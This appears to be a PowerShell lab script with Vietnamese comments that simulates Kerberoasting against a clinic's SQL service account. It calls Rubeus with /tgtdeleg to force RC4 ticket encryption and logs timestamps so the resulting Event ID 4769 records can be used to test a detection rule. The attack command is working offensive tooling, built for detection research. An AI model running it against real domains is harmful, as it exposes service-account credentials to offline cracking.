<#
.SYNOPSIS
    attack_rc4_downgrade_0x17.ps1
    Kich ban 2A (DEFAULT / loud): Kerberoasting ha cap ma hoa RC4-HMAC (0x17) nham vao
    SVC_HIS_Database. Sinh Event ID 4769 voi TicketEncryptionType = 0x17 -> V1 (SC2-V1) bat.
.NOTES
    Lab co lap. MITRE: T1558.003. Chay trong ngu canh tai khoan da chiem (vd BS_BacSi001 @ WS01).
    Can Rubeus /tgtdeleg de ep ve RC4 0x17 (tai khoan bat ca RC4+AES nen native .NET se nhan AES).
    KHONG dung /rc4opsec (loc bo account da bat AES). Rubeus.exe (GhostPack) khong co trong repo,
    tu lay o github.com/GhostPack/Rubeus dat vao C:\Tools. Chi tiet: xem README.md + docs/PROVENANCE_detection_rules.md.

    Chay trong ngu canh tai khoan da chiem (vi du BS_BacSi001 bi chiem o WS01).
#>

$ErrorActionPreference = "SilentlyContinue"
$Rubeus = "C:\Tools\Rubeus.exe"
$Spn    = "MSSQLSvc/SRV02.clinic.local:1433"

Write-Host "[*] [SC2-2A DEFAULT] Kerberoast ha cap RC4 0x17 nham $Spn (muc tieu: V1 bat trung)." -ForegroundColor Cyan
Write-Host "    BAT DAU: $(Get-Date -Format 'o')" -ForegroundColor Yellow

if (-not (Test-Path $Rubeus)) {
    Write-Warning "Chua co Rubeus.exe trong C:\Tools. Tai tu github.com/GhostPack/Rubeus roi chay lai."
    Write-Warning "Khong the ep ma hoa 0x17 bang native PowerShell khi tai khoan ho tro AES -> bo qua pha nay."
    return
}

# Ghi moc ground truth ra CSV de gan nhan .evtx
$GtFile = "C:\ground_truth.csv"
if (-not (Test-Path $GtFile)) { "timestamp,scenario,phase" | Set-Content -Path $GtFile -Encoding UTF8 }
"$(Get-Date -Format 'o'),SC2-2A,START" | Add-Content -Path $GtFile

# /tgtdeleg ep RC4 0x17; KHONG dung /rc4opsec (loc bo account da bat AES -> bo qua SVC_HIS_Database).
& $Rubeus kerberoast /tgtdeleg /spn:$Spn /nowrap | Out-Null

"$(Get-Date -Format 'o'),SC2-2A,END" | Add-Content -Path $GtFile

Write-Host "    KET THUC: $(Get-Date -Format 'o')" -ForegroundColor Yellow
Write-Host "[+] [SC2-2A] Xong. Kiem tra DC01 -> Security log -> Event ID 4769, TicketEncryptionType 0x17." -ForegroundColor Green
